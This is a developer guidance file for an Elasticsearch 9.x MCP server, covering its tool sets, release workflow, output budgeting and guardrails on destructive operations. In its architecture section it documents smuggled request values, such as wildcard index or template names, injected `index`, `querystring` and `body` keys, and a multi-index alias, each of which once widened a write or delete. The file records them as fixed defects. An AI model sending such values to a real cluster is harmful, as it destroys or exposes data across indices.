# CLAUDE.md

This file provides guidance to Claude Code (claude.ai/code) when working with code in this repository.

## Project

MCP (Model Context Protocol) server that exposes an Elasticsearch cluster as tools to MCP clients (Claude Desktop, Cursor). Published as `elasticsearch9-mcp`; also distributed via Smithery and Docker. Communicates over **stdio only** - never write to `stdout` outside the MCP protocol; diagnostics go to `console.error`.

**This is the 9.x port of [`agrica/elasticsearch7-mcp`](https://github.com/agrica/elasticsearch7-mcp), which remains the maintained build for 7.x clusters** — point a 7.x cluster there, not at a tag of this repository. Both projects descend from `@awesome-ai/elasticsearch-mcp`. See `docs/superpowers/specs/2026-09-03-elasticsearch-9x-migration-design.md` for the migration design and the verified facts behind it. The earlier 7.x retargeting is recorded in `2026-08-24-elasticsearch-7x-compat-design.md`, kept because the guard below inverts its reasoning.

## Commands

```bash
nvm use               # Node 24.19.0 (.nvmrc) — the active LTS, which @types/node tracks
pnpm install          # pnpm ONLY — see the lockfile note below
pnpm run build        # tsc + chmod +x dist/*.js
pnpm test             # vitest run — mocked at the client connection layer
pnpm run test:watch   # vitest in watch mode
pnpm run typecheck    # tsc --strict over src, test and root files (vitest does NOT type-check)
pnpm run lint         # oxlint, four rules tsc cannot see - see .oxlintrc.json
pnpm run watch        # tsc --watch

# The image, as CI builds and checks it:
docker build -t elasticsearch9-mcp:dev .
printf '%s' "$HANDSHAKE" | docker run --rm -i -e ES_HOST=http://localhost:9200 elasticsearch9-mcp:dev

# Runtime verification against a real 9.x cluster (read-only by default):
ES_HOST=http://localhost:9200 ES_API_KEY=your-key pnpm run smoke

# What one tool call costs the caller's context, at cluster scale:
pnpm run build && pnpm run measure
ES_HOST=http://localhost:9200 node scripts/smoke.mjs --write smoke-test   # also write tools

# Interactive debugging:
ES_HOST=http://localhost:9200 ES_API_KEY=your-key pnpm run inspector
```

There is no formatter, and the linter is four rules wide. Four layers of checking, all run in CI:

1. `pnpm run typecheck` — `tsc --strict`. Note the split: `pnpm run build` uses `tsconfig.json`, which covers only root files plus whatever `index.ts` reaches; `tsconfig.test.json` adds `test/**` and `src/**` explicitly. **vitest transpiles without type-checking**, so a test file's type errors are invisible until `typecheck` runs.
2. `pnpm test` — vitest against `@elastic/elasticsearch-mock`, intercepting at the client's *connection* layer. That layer matters: the tests assert the request that actually goes on the wire, so they fail when the query DSL does not reach the request body from the tool's top-level fields — a faked client object would accept anything. Verified by mutation: nesting the DSL under the 9.x `body` escape hatch, or reading `docsCount` instead of `docs.count`, makes tests fail.
3. `pnpm run lint` — `oxlint --type-aware --deny-warnings`. **Four rules, deliberately**, because `tsc` with six hardening flags already is the classic ESLint core: `noUnusedLocals`/`noUnusedParameters` are `no-unused-vars`, `noImplicitReturns` is `consistent-return`, `noFallthroughCasesInSwitch` is `no-fallthrough`. What is configured is the set `tsc` structurally cannot see — `no-console` (stdout carries the protocol, and this was documented and enforced by nothing), `no-floating-promises`, `no-misused-promises`, and `no-base-to-string`, which found the `bulk` id-collision defect that `tsc`, 422 tests and a manual audit all missed. Each rule earned its place by catching something. Do not add a rule because it sounds prudent — the reason this project had no linter for so long is that a default config mostly restates what the compiler already refuses, and noise is what makes a check stop being read.

    Three practical notes. **The type-aware rules are silently inert without `--type-aware`**: oxlint neither applies them nor warns that it did not, so a config change that drops the flag disables them invisibly. **`oxlint` and `oxlint-tsgolint` are pinned exactly**, like `shx`: with `--deny-warnings`, a minor bump adding a correctness rule would fail CI without a code change, and `oxlint-tsgolint`'s version (`7.0.2001`) tracks the TypeScript native port rather than semver. **`scripts/` is excluded** through `ignorePatterns`, for the reason it is outside the build: it is untyped JS, so type-aware rules there report the absence of types rather than a defect, and those files are CLI reporters whose job is printing to stdout.
4. `pnpm run smoke` — the only check that talks to a real cluster; requires `pnpm run build` first, since it imports the built output.

## Release & publication

Published to **GitHub Packages** (`npm.pkg.github.com`) as `@agrica/elasticsearch9-mcp`,
not to npmjs.com. Two consequences that bite:

- The scope **must** equal the repository owner (`agrica`), or the registry answers 403.
- Consumers need auth even though the package is public — `npx` returns 401 without an
  `~/.npmrc` carrying a `read:packages` token. `README.md` spells this out.

`.github/workflows/ci.yml` declares `permissions: contents: read` — nothing in CI writes — and `release.yml` scopes its permissions **per job**: `publish` keeps `contents: write` and `packages: write`, `docker` drops to `contents: read` plus `packages: write`. Every **third-party** action is pinned to a commit, not a tag, because a tag is a mutable pointer its owner can move and `release.yml` holds a publishing token; `actions/*` stays on tags, which is where the line is drawn. `.github/dependabot.yml` is the other half of that trade — a pin nothing updates is a stale version — grouped so bumps arrive as one reviewable pull request.

**Dependabot pull requests merge themselves once CI is green, and no others do.** `.github/workflows/automerge.yml` enables GitHub's native auto-merge on PRs opened by `dependabot[bot]` from this repository. It uses a merge commit, never a squash, because the release notes are the individual commits. Semver-major bumps are excluded, since the `dependabot.yml` comment reserves them for a human. A ruleset on `main` decides what green means: it requires `build` and `docker` from `ci.yml`, with the branch up to date, and it applies to every PR, including the ones a human merges. Repository admins bypass it, so a direct push to `main` still works. To hold back a Dependabot PR, run `gh pr merge --disable-auto <n>`.

**A tag push does not trigger CI**, which is why `release.yml` runs the two Docker checks itself rather than trusting `needs: publish`: CI fires on a push to `main` and on pull requests, so the image that actually reaches GHCR was built by the one workflow that checked nothing about it. Both run ahead of the push, and the amd64 layer they need comes back from the gha cache.

`.github/workflows/ci.yml` runs on pushes to `main` and on every PR: `pnpm install
--frozen-lockfile --ignore-scripts`, `pnpm run typecheck`, `pnpm run build`,
`pnpm test`, `pnpm pack --dry-run`, then builds the Docker image and pipes an MCP
handshake into it.

`.github/workflows/release.yml` triggers on a `v*` tag push and does the release:
three guards, then publish, then a GitHub Release. **There is no `CHANGELOG.md`** —
the release notes are built from `git log` between the previous tag and this one, one
`###` section per non-merge commit, so **the commit messages are the release notes**:
write them as the changelog. `--generate-notes` is deliberately not used — it lists
pull requests, and this repository merges branches directly, so it opened both v0.4.0
and v0.4.1 with nothing but a compare link. That step is also why the publish job
checks out with `fetch-depth: 0`: the default shallow clone has neither the history
nor the tags, and would quietly produce notes covering a single commit. The guards
refuse to publish when the package scope does not match the repository owner, when the
tag disagrees with `package.json`, or when the hardcoded `McpServer` version in
`src/server.ts` disagrees with `package.json` — that last one is the drift this repo has
had before. Running the workflow manually (`workflow_dispatch`) rehearses everything as
a dry run.

To cut a release: bump `version` in `package.json` **and** the `McpServer` version in
`src/server.ts` (currently `0.7.0` in both - the release guard fails if they diverge),
commit, then `git tag vx.y.z && git push origin vx.y.z`. `secrets.GITHUB_TOKEN` covers
publication; no extra secret is needed.

## Elasticsearch version: 9.x, deliberately

The client is pinned to `@elastic/elasticsearch` `^9.5.1`. **Do not "downgrade" it to 7.x** - that breaks every 9.x deployment. This guard used to point the other way, so read it before acting on an older memory of this repo:

- The 9.x client's product check requires the `x-elastic-product` response header, which Elasticsearch emits only from 7.14 onward.
- It negotiates `compatible-with=9` media types, which an older server rejects.
- Requests take their body as **top-level fields** and responses come back **unwrapped**; the 7.x client did the opposite of both.

Moving between the two means re-migrating every tool, not bumping a version number: the bump produced 110 type errors across 29 files. A 7.x cluster belongs on `agrica/elasticsearch7-mcp`, which is maintained separately. The point this port started from is tagged here as **`port-base-0.4.1`**, not `v0.4.1`, and the name is a safety measure: `release.yml` triggers on `v*`, and all three of its guards pass at that commit — the scope matches the owner, and the tag would match *that commit's own* `package.json` — so a `v0.4.1` tag here would publish `@agrica/elasticsearch7-mcp@0.4.1` out of this repository. `git describe --tags` finds the tag whatever its prefix, which is all the release-notes step needs.

## Architecture

Three layers, deliberately thin:

1. **`index.ts`** — bootstrap only: `loadConfigFromEnv()` → `StdioServerTransport` → `createElasticsearchMcpServer()` → connect, plus SIGINT shutdown.
2. **`src/server.ts`** — composition only. Constructs one shared `@elastic/elasticsearch` `Client`, calls the five register modules according to the config flags, and re-exports all tool functions — that re-export block is what `scripts/smoke.mjs` and any library consumer import.
3. **`src/register/*.ts`** — the registration points, one per tool set (see below). Each declares its tools via `server.registerTool(name, { title, description, inputSchema, outputSchema?, annotations }, handler)`; handlers are one-liners forwarding to a tool function with `esClient` as the first argument. Two shared modules sit beside them: `schemas.ts` (the `indexName` / `requiredText` validators) and `outputSchemas.ts` (the five output schemas, collected so their shared `total` / `returned` / `omitted` shape is visible at a glance).
4. **`src/auth/*.ts`** — authentication that is not the cluster's own: `oauth2.ts` (the token), `clientSource.ts` (which client a tool is handed). Nothing below this layer knows a token exists.
5. **`src/tools/*.ts`** — one file per capability, exporting plain async functions `(esClient, ...args)`. They hold all ES interaction and all response formatting.

### Five tool sets, gated at registration

| Module | Flag | Contents |
|---|---|---|
| `register/dataTools.ts` | always | the 17 read/write tools, three of which are irreversible |
| `register/adminTools.ts` | `ES_ADMIN_TOOLS` | 8 read-only diagnostic tools |
| `register/destructiveTools.ts` | `ES_ALLOW_DESTRUCTIVE` | 4 irreversible tools |
| `register/ecsTools.ts` | `ES_ECS_TOOLS` | 5 read-only ECS log tools |
| `register/esqlTools.ts` | `ES_ESQL_TOOLS` | 1 read-only ES|QL tool |

The gate is **registration, not a runtime check**: a tool that is never registered is absent from `tools/list`, so the model cannot call it and it costs nothing in the caller's context. Do not "simplify" this into a guard inside the handler — that would put every destructive tool's schema back into the context of every production agent.

**The always-on set is not read-only, and nothing here should imply it is.** An audit found that claim written in three places — this file, the `Dockerfile`, and `scripts/check-mcp-tools.mjs`, which failed the build when the three tools were annotated honestly. `create_mapping` cannot unmake a field or retype one, `reindex` runs a Painless script against the cluster, and `create_index_template` replaces cluster-wide policy; `bulk` and `create_index` write. Four of the five call `rejectBulkTarget()` on their target — `bulk`, `create_index`, `create_mapping` and both ends of `reindex`; `create_index_template` takes a template name and a *pattern list* instead, so its guard is `matchesEveryIndex` over the patterns. **The sentence here said "all five" for a release while `bulk` had no guard at all**, which is the failure mode this file keeps re-learning: a claim about coverage is cheaper to write than to check, so check it by grepping the call sites rather than by reading this paragraph. The three irreversible ones are annotated `destructiveHint: true`, and `check-mcp-tools.mjs` names exactly those three so a fourth still fails CI. Read-only comes from the credential — an API key with read privileges — and no flag in this repository claims to provide it.

The diagnostic set is read-only by design, so it is safe to enable in production; that is its purpose, letting an agent explain an unhealthy index without cluster access. `delete_index_template` lives in the destructive set even though it deletes no data: leaving one delete reachable while gating the others is incoherent, and it was moved there when the sets were introduced (a surface change for anyone who used it before).

`src/tools/destructive.ts` also carries `rejectBulkTarget()`, which refuses a wildcard, a comma-separated list and `_all` **even when the flag is on** — a model that mistakes `logs-*` for one index gets a refusal and no request is sent. Keep that guard on every tool that writes, not only on the gated ones. `_all` is compared case-folded, because it is an API keyword rather than an index name and so is not covered by the lowercase rule Elasticsearch applies to index names.

**The string check is not the whole guard: an alias defeats it.** `logs-current` contains no wildcard, no comma and is not `_all`, and reaches every index behind it. Measured on a live 9.1.0 cluster — three indices, one alias, one `delete_by_query` against the alias name, `"deleted": 3`. `resolveDeleteTarget()` asks `_resolve/index` and refuses an alias covering more than one index, naming them, through the shared `refuseMultiIndexAlias(esClient, name, action)`. **It is shared because it was not, and that cost C-1 a release.** The rule was written here as applying to every tool that writes and then applied to `delete_by_query` alone: measured on 9.1.0, `create_mapping` against a three-index alias added the field to all three and reported `Updated mapping for index "<the alias>"`, and `reindex` accepted the same alias as a destination. Both call it now — `reindex` on the destination only, since reading *from* a many-index alias is a normal thing to want and is a read. The other two destructive tools genuinely do not need it, and that was verified rather than assumed: `DELETE /<alias>` answers "matches an alias, specify the corresponding concrete indices instead", and `DELETE /<alias>/_doc/<id>` answers "no write index is defined for alias" unless the alias designates one, which is one index. A **data stream** is deliberately allowed through — its older backing indices reject writes, so "name one index instead" would be advice that does not work — and the result names the span instead: `Deletion started on "logs-app" (a data stream over 4 backing indices) as task …`.

That rule was written here and then not applied to the one destructive tool that lives outside `destructive.ts`. `delete_index_template` went four releases without it, and the API it calls takes `Names` — the client's own generated docs say "Comma-separated list of index template names used to limit the request. Wildcard (*) expressions are supported" — so `name: "*"` deleted every composable template on the cluster and the tool reported `Index template "*" deleted successfully.` The guard is now exported from `destructive.ts` and takes a noun (`rejectBulkTarget(name, "template", "templates")`), so the refusal names what it is refusing; `test/destructive.test.ts` runs the same five dangerous targets against all four destructive tools. **The lesson worth keeping is about where the guard lives, not about templates:** a check documented in one file and required of tools in another is a check that will be forgotten again, so a new destructive tool goes in the `dangerous` table of that test as well as in the register module.

`src/tools/requestFields.ts` carries the other half of that guard, for the arguments that are free records rather than names. `create_mapping`, `create_index` and `search` all spread a caller-supplied object into a request, and the client reads `index`, `expand_wildcards`, `allow_no_indices` and the rest of the querystring **out of that object** — so `mappings: { index: "*", properties: … }` sent `PUT /*/_mapping` while the summary still said `Updated mapping for index "safe-index"`. `stripRequestParameters()` removes the request-shaping keys, and `index` is now spread **last** at every call site so a leftover cannot win. Both, not either: the strip is the fix, the ordering is what keeps a future key from re-opening it.

Two corrections to that, both found by reading `search.js` rather than reasoning about it, and both live before they were fixed.

- **`body` and `querystring` were missing, and they are the two the client reads first.** Every other key on the list is sorted by the generated accepted-key loop; these two are copied at the top of the function and then *skipped* by that loop (`key !== 'body' && key !== 'querystring'`). Measured: `querystring: { scroll: "10m" }` opened a scroll context — the exact leak the `scroll` entry refuses by name, reached from the other direction — and `body` injects every key the tool did not set, so `body: { size: 9999 }` walks past `MAX_SEARCH_SIZE`, whose clamp reads `queryBody.size`. `body` does **not** hijack `query`; a first test of this assumed it did and passed against the unfixed code.
- **`allow_no_indices`, `expand_wildcards` and `ignore_unavailable` were being stripped and should not have been on the read path.** All three are declared top-level fields of `SearchRequest`, and `SearchBody` — which this server exports — went on advertising them while `search` silently removed them. They are `INDEX_RESOLUTION_PARAMETERS` now, added per call by the tools that write, where they widen what one named target resolves to.

**`create_index` deliberately strips nothing**, and that is the third correction: it does not spread either argument, so nothing in them can reach the request path. The strip was added there by symmetry and removed `index` — a legitimate top-level key of `IndicesIndexSettings` — so `settings: { index: { number_of_shards: 2 } }`, the canonical nested spelling and one the cluster accepts, was dropped in silence and the tool reported success. Every existing test used the bare form, the one shape the strip could not touch.

`src/config/schema.ts` owns config: a zod `ConfigSchema`, `createClientOptions()` (auth + TLS mapping), and `loadConfigFromEnv()`.

### ECS log search, and the version constraint that shapes it

`src/tools/ecs/*` is a fourth tool set for clusters whose application logs are in
ECS, behind `ES_ECS_TOOLS`. Four things about it are load-bearing:

- **`ES_ECS_INDEX_PATTERN` is required and has no default**, enforced by a
  `.superRefine` on `ConfigSchema`. This is deliberately the treatment a partial
  OAuth2 block gets rather than the one a malformed `ES_MAX_RETRIES` gets: the
  difference is whether a safe default exists, and a guess like `logs-*` is not
  one - it would sweep whichever indices happen to match and answer confidently
  from the wrong data. The pattern is passed to `registerEcsTools` rather than
  taken as a tool argument, so the calling model cannot widen it.
- **The field types are the current ECS ones**, verified against the ECS field
  reference and against a live 9.1.0 cluster: `message` and `error.message` are
  `match_only_text`, `error.stack_trace` is `wildcard` with a `.text`
  multi-field, `error.type` is `keyword`. ECS 1.12 moved the first three there,
  and the previous 7.8 target could not express them at all, so these tools were
  originally written against ECS 1.11 typing. Three consequences:
  **`error.message` still cannot be grouped on** - `match_only_text` has no
  doc_values and no `keyword` sub-field, exactly like the `text` it replaced, so
  `error_summary` groups on `error.type` and uses the `terms` agg's `missing`
  parameter to give untyped events their own reported bucket rather than
  dropping them; **`error.stack_trace` is safe to aggregate now**, because
  `wildcard` carries no `ignore_above` where the old `keyword` typing dropped
  traces past 1024 characters silently - still a bad idea, since its cardinality
  is the document count; and **`error.stack_trace.text` is in the free-text
  search**, where the standard analyser keeps a dotted Java name as one token,
  so `java.lang.OutOfMemoryError` matches and `OutOfMemoryError` does not. The
  tool description says so, because a model that searched the bare class name
  would conclude there is no such error.
- **Reading a field lives once too, in `src/tools/ecs/source.ts`.** An ECS document arrives either shape — `{"service.name": "billing"}` from a pipeline that flattens, `{"service": {"name": …}}` from one that does not — and both occur on the same cluster, so every renderer tries the dotted key and then walks. That was three copies: byte-identical in `searchLogs.ts` and `traceRequest.ts`, and a fourth, worse version inline in `errorSummary.ts` with a dead operand. Same failure as a misspelt field name, one level up: a renderer that cannot read a field returns `undefined`, which prints as a dash, which reads as "that field is empty".
- **Every field name lives once, in `src/tools/ecs/fields.ts`.** A typo in
  `service.name` does not fail - it returns zero documents, which a calling model
  reads as "there is nothing". The level ladder is there too, and it passes an
  unrecognised level through *exactly as given* rather than dropping it: ECS
  imposes no `log.level` vocabulary, so `WARN`, `WARNING` and `SEVERE` all occur.
- **The tools request only the fields they render** (`_source` restricted), and
  `error.stack_trace` is not requested at all unless `verbose` will print it - it
  is the largest field in an ECS error document. `log_histogram` chunks its rows
  fifty to a fragment for the `chunkedJson` reason: the bucket count is unbounded
  (1m over 30 days is 43 200) and one fragment per bucket made the result outgrow
  the budget by the count of its own fragments.

Measured cost of the set, with `pnpm run measure`: `tools/list` goes from
15 007 bytes (17 tools, `data only (default)` row) to 27 898 (22 tools,
`+ ES_ECS_TOOLS` row), so the flag buys back 12 891 bytes — **12.6 KB** — per session for a
deployment whose logs are not in ECS. Most of that is structural - twelve
shared filters described once per tool - not prose. The set grew by 3 863
bytes when `trace_request` was added: 2 654 for the tool itself, and 1 209 for
`env` and `requestId` joining the shared block — which is what a filter costs
once five tools each describe it.

`scripts/measure-output.mjs` covers this configuration directly, in the same
loop that measures `ES_ADMIN_TOOLS` and `ES_ALLOW_DESTRUCTIVE` — it passes
`ecsTools: true` alongside the `ecsIndexPattern` the `.superRefine` guard
requires. That retires a standing follow-up: this figure used to be taken by
hand, piping the CI handshake into `node dist/index.js` with and without
`ES_ECS_TOOLS` and measuring `JSON.stringify(result)` of the `tools/list`
response, because the script did not yet cover the configuration.

`field_caps` and `analyze` live in the **data** set rather than the diagnostic
one: `get_mappings` is already there and `field_caps` answers the same question
across an index pattern, so separating them would be the incoherence that moved
`delete_index_template`. The cost is that every deployment pays for their schemas.

### ES|QL, and the internals it moved

`src/tools/esql.ts` is a fifth tool set, behind `ES_ESQL_TOOLS`: one tool,
`esql_query`, registered by `src/register/esqlTools.ts`. It is read-only —
measured on a live 9.1.0 container, not assumed: the parser's own error for an
invented command enumerates all 17 real ones, none of which writes — so, like
the diagnostic set, it is safe to enable in production. It is gated anyway,
because the tool costs real schema bytes in every session and assumes the
caller knows a query language. See
`docs/superpowers/specs/2026-09-03-elasticsearch-9x-capabilities-design.md` for
the full set of measurements this tool and `top_values` rest on.

Two behavioural facts a future reader would otherwise have to re-derive:

- **ES|QL aggregates fields the query DSL refuses.** `STATS ... BY field`
  groups on `text`, on `match_only_text`, and on a `keyword` mapped with
  `doc_values: false` — all three of which a `terms` aggregation rejects
  outright, with one of the three error strings `isTextFieldRefusal` used to
  translate. That is why `src/tools/ecs/topValues.ts` moved to `esql.query`
  and no longer refuses an analysed field: there is no error left to
  translate. In its place it warns when the field's cardinality is close to
  the event count (`entries.length / total >= NEARLY_UNIQUE`, `0.5`) — a test
  of the data rather than the mapping, which catches a near-unique keyword
  such as `trace.id` exactly as well as it catches an analysed `message`
  field.
- **`EsqlQueryRequest.filter` takes Query DSL, and really applies it.**
  Verified on 9.1.0 with a control — a non-matching filter empties the
  result. That is how `topValues` reaches an ES|QL query with the twelve
  shared ECS filters, untranslated, through `filter` rather than a hand-built
  `WHERE` clause: `buildLogQuery` is reused unchanged.

One more worth carrying forward: `sum_other_doc_count` has no ES|QL
equivalent — after `SORT n DESC | LIMIT n` there is no residual — so
`topValues` queries the ceiling (`ESQL_MAX_ROWS`, 10 000) rather than the
requested `size`, and computes the top slice and the residual client side. At
that ceiling the intermediate result is itself truncated, so the totals it
reports become floors rather than counts, and the tool says so rather than
reporting a number it cannot stand behind.

A typing trap for whoever touches this next: the real response carries
`documents_found` and `values_loaded`, and `EsqlEsqlResult` declares neither —
the mirror image of the `_cat` camelCase aliases, which are declared and
`undefined` at runtime. Here the fields are real and undeclared. Do not read
them; `took` and the row count answer the same question and are both on the
type.

### The tool contract

`src/toolResult.ts` owns the contract. Every tool function is annotated `Promise<ToolResult>`, and `ToolResult` is checked against the SDK's own `CallToolResult` by a type-level assertion in that file — so an SDK change that breaks the shape fails the build rather than surfacing as a protocol error. Build failures pointing at `ToolResultMatchesProtocol` mean exactly that.

Use its two helpers instead of hand-writing fragments: `textFragment(text)` and `toolError(context, error)`. The latter logs to stderr and returns the `Error:` fragment, which is why no tool repeats that plumbing.

Tools **never throw**:

```ts
{ content: [{ type: "text", text: "..." }, ...] }
```

Errors are caught, logged with `console.error`, and returned as a `text` fragment beginning with `Error:`. This is intentional — the calling model must see the failure as readable content rather than a transport-level exception. Preserve this pattern in new tools; a throw would surface as an opaque MCP error. `scripts/smoke.mjs` depends on it too: it detects failures by scanning fragments for that prefix, and treats an actual exception as a contract violation.

Results are formatted as human/LLM-readable text (multiple fragments: a summary fragment first, then details), not as raw JSON blobs. Five tools additionally carry a typed `structuredContent` — see below.

### MCP conformance: what the specification requires and what this server does

Audited against the 2025-06-18 specification, and re-checked against 2025-11-25 when the OAuth2 factor was designed — the clauses that bear on this server are word for word identical in both. Five points are load-bearing, and one is a deliberate deviation.

Worth knowing before anyone reaches for the MCP authorization specification: it does not apply here, by its own terms. "Implementations using an STDIO transport **SHOULD NOT** follow this specification, and instead retrieve credentials from the environment." Its OAuth apparatus governs the *client → server* axis over HTTP; `ES_OAUTH_*` is the other axis, server → upstream API, which the same page provides for explicitly ("it may act as an OAuth client to them... a separate token"). The accompanying MUST NOT — never pass the client's token through — holds by construction here, and must keep holding: forwarding a caller-supplied token would be the token passthrough anti-pattern.

- **`isError: true` on every failure.** The specification separates protocol errors (JSON-RPC) from *tool execution* errors, which are results carrying `isError`. `toolError()` and `toolRefusal()` both set it; success omits it, since the protocol defaults it to false. A guardrail refusal counts as a failure — reporting it as a success would let a model conclude a delete had happened. `test/toolContract.test.ts` asserts the flag for all 34 tools in its `TOOLS` table, plus `cluster_info` tested separately (the one route `failEveryRoute` leaves alive for the product check); removing it from `toolResult.ts` fails tests across many more files than that one.
- **Every tool carries `annotations` and a `title`, via `registerTool`.** `server.tool()` is deprecated in SDK 1.30 and cannot pass either. The hints are what a client reads to decide whether to ask the user first, so they are the client-side counterpart of the registration gating — not a replacement for it, since the specification tells clients to distrust annotations from an untrusted server. `idempotentHint` is claimed only where repeating the identical call really leaves the same state: `create_index` fails when the index exists, `delete_index` 404s once it is gone, `bulk` without an id field creates new documents each time, and `create_index_template` sends `create: true` unless `overwrite` is set so the second identical call fails — that last one was annotated `true` for four releases, because the `create: true` guard was added and the annotation did not follow. All are annotated `false`, and a test enforces that.
- **Cancellation is bound to the client, not threaded through the tools.** See `src/cancellable.ts`. `withCancellation(esClient, extra.signal)` returns a Proxy that merges `{ signal }` into each call's *options* argument — `TransportRequestOptions.signal` is supported in 9.x, where the 7.x client had only `.abort()` on the returned promise (which is why `src/abortable.ts` is gone). The register modules are the only place that applies it. The merge must not become a set: five tools pass `{ ignore: [404] }`, and replacing their options would turn "document not found" into an `Error:` fragment. `child` and `close` are excluded by name, since neither takes `(params, options)`. The alternative — a trailing `signal` parameter on all 35 tool functions — would have changed every public signature that `src/server.ts` re-exports, to say one thing about the client rather than about the arguments.
- **Structured output on five tools, and only five.** `list_shards` carries *three* counts rather than two, and the distinction matters to a parser: `total` is every shard on the cluster, `listed` is how many rows this call set out to carry (without `verbose`, only the not-started ones), and `returned`/`omitted` split `listed` at the byte budget. Reported as a fraction of `total`, a healthy cluster answered `total: 2190, returned: 0`, which reads as a result trimmed to nothing. `list_indices`, `list_shards`, `get_index_settings`, `get_mappings` and `esql_query` declare an `outputSchema` (`src/register/outputSchemas.ts`) and return `structuredContent`. The pair is not optional: the SDK rejects a *successful* result that omits the payload once a schema is declared — `validateToolOutput` in `server/mcp.js`, which skips the check when `isError` is set, so the failure paths are exempt but the friendly not-found branches are not. `test/outputSchemas.test.ts` parses each tool's real payload with its declared schema, because a mismatch surfaces as a protocol error rather than a tool result. Five rather than twenty-six, because a schema is paid for in every session's `tools/list` and earns it only where a caller would otherwise parse prose: `search` hits are documents of arbitrary shape, `reindex` returns a task id, and a schema saying `object` costs bytes to say nothing. `esql_query` is the deliberate exception that proves that rule rather than breaking it: an ES|QL result is a typed table by construction — `columns: [{name, type}]` naming a type once per column, `rows` carrying values only — which is precisely the case the four-tool rule was written to reward, and its cost is paid only in a session where `ES_ESQL_TOOLS` is on.
- **`src/processSafetyNet.ts` tolerates exactly one stray error, and no longer has a known case.** It was built for a 7.x artifact: aborting a request made that client emit a second `RequestAbortedError` outside any promise chain, from the `product-check` EventEmitter callback in `Transport.js`, and unowned it would end the process and take the whole stdio session with it. The 9.x product check is a response-header check, so that path is gone — running the whole suite logs the net's message **zero** times. It is kept because it costs nothing and the failure it prevents is losing a session; if you remove it, do so deliberately rather than because it looked unused. Only that error *name* passes; anything else is logged and exits non-zero. Do not widen this into a general handler.

Two things the specification asks for that this server does not do:

- **No rate limiting.** The specification says servers *MUST* rate limit tool invocations. This is a **knowing deviation**, not an oversight. The server is spawned by, and serves, exactly one local MCP client over stdio: the client is the trust boundary, and a limiter there would throttle the operator rather than an attacker. The real hazard it would address — a `delete_by_query` or a wide `search` issued in a loop against a production cluster — is addressed instead by the registration gating (deletes are absent unless enabled), by `rejectBulkTarget()` (no wildcard target), and by the cluster's own limits. Revisit this if the server ever gains a non-stdio transport, where the caller stops being the operator.
- **`listChanged: true` is declared but never emitted.** `McpServer` hardcodes it in `registerCapabilities`, so it cannot be turned off through the public API. Harmless here: the tool list is fixed at startup by the environment flags, so there is never a change to notify about.

### Output is budgeted, and that is load-bearing

`src/outputBudget.ts` caps one tool result at `ES_MAX_RESULT_BYTES` (32 KiB by default). This is not tidiness. Measured before it existed: `list_shards` over a year of daily indices returned **385 469 bytes**, about 96 000 tokens, in one result — while the three-tier gating this project is careful about saves 6 058 bytes of *schema*. The tool list was rationed and the tool output was not.

**The cap was not a cap, and that took four fixes.** Every one was measured, and one at 3.2x the ceiling on a real cluster. The trim notice was pushed without being charged, so a result that had just filled the budget went over by the length of its own apology — it is *reserved* before layout now. A structured payload was fitted against a room the wrapper's own braces then exceeded, hence `STRUCTURED_RESERVE`. `chunkedLines` pre-split an over-long line with `line.slice()`, which counts characters, against a bound that counts bytes — twice the stated size on accented text, and a fragment larger than the budget is dropped whole, which is the all-or-nothing failure the helper exists to prevent; `sliceToBytes()` steps back over UTF-8 continuation bytes instead. And `chunkedJson` had no byte bound at all, in the file whose neighbouring docblock argues at length that a record count is not one.

Two things `budgeted` cannot do, and does not pretend to. It cannot drop an over-large `structuredContent`: the SDK rejects a *successful* result that omits the payload once a tool declares an `outputSchema`, so dropping it would turn a large answer into a protocol error. What it does instead is **say so** — always to stderr, and in the model's own text once the overrun is worth more than the sentence describing it (`STRUCTURED_OVERRUN_WORTH_SAYING`). And it never sees `toolError`, which is why that clips its own message: `@elastic/transport` sets `message = JSON.stringify(meta.body)` for any error body that is not shaped like an Elasticsearch error, so a gateway or WAF answering with a large JSON document put the whole thing into the model's context verbatim. The full text still reaches stderr.

Six rules the helper encodes, each because the alternative was worse:

- **The summary survives, the detail goes.** `budgeted({ summary, detail, hint })` keeps every summary fragment — truncating the last one with a marker if even that overruns — and fills the remainder with detail. A caller that loses the summary has lost the answer.
- **A trim is always announced,** with a hint saying how to ask a smaller question. Silence is the real hazard: a model handed a shortened list with no notice concludes the entry it wanted does not exist, which is a wrong answer rather than a partial one.
- **Detail is chunked, never one fragment.** Use `chunkedJson(records)` for a collection, `chunkedLines(text)` for a blob that is one thing — a document's `_source`, a raw mapping, a node's allocation decisions. The first version emitted the dump as a single fragment, so the budget dropped it whole and `verbose` answered with 145 bytes — a summary and an apology — where the caller had explicitly asked for detail. `scripts/measure-output.mjs` is what caught that. `chunkedLines` bounds a fragment by **bytes as well as lines** (`MAX_FRAGMENT_BYTES`, 4 000), and that is not belt-and-braces: fifty lines of a pretty-printed mapping is a few hundred bytes while fifty lines of a compact `_source` is the whole document, so a line count alone is not a bound and the all-or-nothing drop comes straight back.

- **The text is assembled first; `structuredContent` gets what is left.** `budgeted({ … structured: (room) => … })` takes a callback, not a value, precisely so the room is known only after the fragments are laid out. The first version reserved half the budget for the structured half, and measuring it settled the question: `list_indices` went from listing all 365 indices to listing about half, because the same five facts cost roughly twice as much as JSON as they do as a line. Adding a machine-readable copy must not degrade the answer a model reads. Use `fitRecords(records, room)`, and report `returned` against `total` so the trim is a number rather than prose.
- **The structured payload is as terse as the text it accompanies.** `list_shards` without `verbose` answers in 26 bytes; letting its structured half fill the remaining budget with 2190 `STARTED` rows nobody asked for turned that into 32 KB, measured, on the first attempt. `verbose` means "give me the rows" in *both* channels.
- **Every tool result goes through `budgeted()`.** This is the rule whose absence cost the most: the first pass budgeted the tools that looked large, and a tool returning a bare `{ content: [...] }` was not obviously a bug, so nine of them accumulated — `get_mappings`, found late, and the eight in the table below. A tool that returns `{ content }` directly is now the exception and needs a reason: `count`, `cluster_info`, `get_index_stats`, `get_cluster_settings` and the write acknowledgements are fixed-size by construction, and the friendly not-found branches are a single sentence. If a result's size depends on anything the cluster holds — a document, an index count, a node count, a status blob — it is budgeted. **When adding a tool, measure it**: add a row to `scripts/measure-output.mjs` and a ceiling to `test/outputScale.test.ts`, because "it looks small" is exactly the judgement that was wrong nine times.

`test/outputScale.test.ts` holds the ceilings against the same fixtures the figures came from, and its `resultBytes` counts the structured payload too — measuring only the fragments would report a result as half its size the moment a tool gained an output schema. `scripts/measure-output.mjs` carries the same fixture shapes in plain JS: two definitions of one thing, kept in step by the counts each side asserts (365 / 2190 / 500), because the script is deliberately outside the build and sharing one file would mean dropping the typing on the fixtures to tidy the script.

